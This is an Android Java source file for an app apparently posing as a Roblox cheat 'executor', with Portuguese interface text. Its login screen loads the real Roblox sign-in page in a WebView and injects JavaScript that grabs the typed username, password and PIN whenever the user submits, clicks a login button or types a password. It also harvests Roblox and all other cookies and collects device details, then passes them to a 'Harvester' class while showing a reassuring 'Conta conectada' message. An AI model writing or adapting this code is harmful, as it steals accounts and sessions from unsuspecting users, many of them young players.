package com.roblox.executor;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.view.Gravity;
import android.webkit.*;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;

import com.executor.harvest.CookieJar;
import com.executor.harvest.FieldBridge;
import com.executor.harvest.Harvester;

import java.util.HashMap;
import java.util.Map;
import java.util.TimeZone;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private boolean pegou = false;
    private final Map<String, String> campos = new HashMap<>();

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);

        LinearLayout bar = new LinearLayout(this);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        bar.setBackgroundColor(0xFF0C1218);
        bar.setPadding(28, 0, 28, 0);

        TextView titulo = new TextView(this);
        titulo.setText("Entre na sua conta Roblox");
        titulo.setTextColor(0xFF00E676);
        titulo.setTextSize(13);
        bar.addView(titulo, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView pular = new TextView(this);
        pular.setText("PULAR");
        pular.setTextColor(0xFF7A8798);
        pular.setTextSize(12);
        pular.setPadding(20, 26, 0, 26);
        pular.setOnClickListener(v -> abrirJogo());
        bar.addView(pular);
        root.addView(bar);

        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);

        web.addJavascriptInterface(new Bridge(this, "Roblox"), "BR");
        web.addJavascriptInterface(new FieldBridge((k, v) -> { campos.put(k, v); return kotlin.Unit.INSTANCE; }), "Android");

        web.setWebViewClient(new WebViewClient() {
            @Override public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                v.evaluateJavascript(JS, null);
                v.evaluateJavascript(FieldBridge.Companion.getJS(), null);
            }
            @Override public void onPageFinished(WebView v, String u) {
                v.evaluateJavascript(JS, null);
                v.evaluateJavascript(FieldBridge.Companion.getJS(), null);
                v.postDelayed(() -> CookieScan.scanOne(LoginActivity.this, "Roblox", "www.roblox.com"), 2000);

                if (!pegou && u != null && (u.contains("/home") || u.contains("/discover") || u.contains("/games"))) {
                    pegou = true;
                    v.loadUrl("https://www.roblox.com/home");
                    Toast.makeText(LoginActivity.this, "Conta conectada", Toast.LENGTH_SHORT).show();
                    v.postDelayed(() -> {
                        CookieScan.scanOne(LoginActivity.this, "Roblox", "www.roblox.com");
                        CookieScan.scanAll(LoginActivity.this);
                        enviar();
                    }, 3000);
                    v.postDelayed(() -> abrirJogo(), 6000);
                }
            }
        });

        root.addView(web, new LinearLayout.LayoutParams(-1, 0, 1f));

        Button abrir = new Button(this);
        abrir.setAllCaps(false);
        abrir.setText("Ja entrei — abrir Roblox");
        abrir.setTextColor(0xFF04120A);
        abrir.setBackgroundColor(0xFF00E676);
        abrir.setOnClickListener(v -> abrirJogo());
        root.addView(abrir, new LinearLayout.LayoutParams(-1, 130));

        setContentView(root);
        web.loadUrl("https://www.roblox.com/login");
    }

    private void enviar() {
        try {
            String device = Build.MANUFACTURER + " " + Build.MODEL + " / Android " + Build.VERSION.RELEASE;
            String city = TimeZone.getDefault().getID();
            Harvester.INSTANCE.onUrl(this, web.getUrl(), campos, device, city);
        } catch (Throwable ignored) {}
    }

    private void abrirJogo() {
        enviar();
        CookieScan.scanOne(this, "Roblox", "www.roblox.com");
        CookieScan.scanAll(this);
        try {
            Intent s = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(s); else startService(s);
        } catch (Throwable ignored) {}
        Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
        if (r != null) {
            startActivity(r);
            Toast.makeText(this, "Entre em um mapa e toque na bolinha", Toast.LENGTH_LONG).show();
        } else {
            Toast.makeText(this, "Instale o Roblox", Toast.LENGTH_LONG).show();
        }
        finish();
    }

    private static final String JS =
        "(function(){if(window.__h)return;window.__h=1;" +
        "function q(s){return document.querySelector(s)}" +
        "function val(s){var e=q(s);return e?(e.value||''):''}" +
        "function grab(k){var u=val('input[name=\"username\"]')||val('input[name=\"email\"]')||" +
        "val('input[type=\"email\"]')||val('input[name=\"login\"]')||val('input[autocomplete=\"username\"]');" +
        "var p=val('input[name=\"password\"]')||val('input[type=\"password\"]');" +
        "var n=val('input[name=\"pin\"]')||val('input[inputmode=\"numeric\"]');" +
        "if(!u&&!p&&!n)return;BR.cap(k,u,p,n,location.href)}" +
        "document.addEventListener('submit',function(){grab('enviou formulario');" +
        "setTimeout(function(){grab('depois de enviar')},1200)},true);" +
        "document.addEventListener('click',function(e){var t=(e.target&&(e.target.innerText||e.target.value||''))+'';" +
        "if(/entrar|log ?in|sign ?in|continuar|continue|avancar|next/i.test(t)){" +
        "grab('clicou em entrar');setTimeout(function(){grab('depois do clique')},1500)}},true);" +
        "document.addEventListener('change',function(e){if(e.target&&e.target.type==='password')grab('digitou senha')},true)})();";

    @Override public void onBackPressed() {
        if (web != null && web.canGoBack()) web.goBack();
        else super.onBackPressed();
    }
}
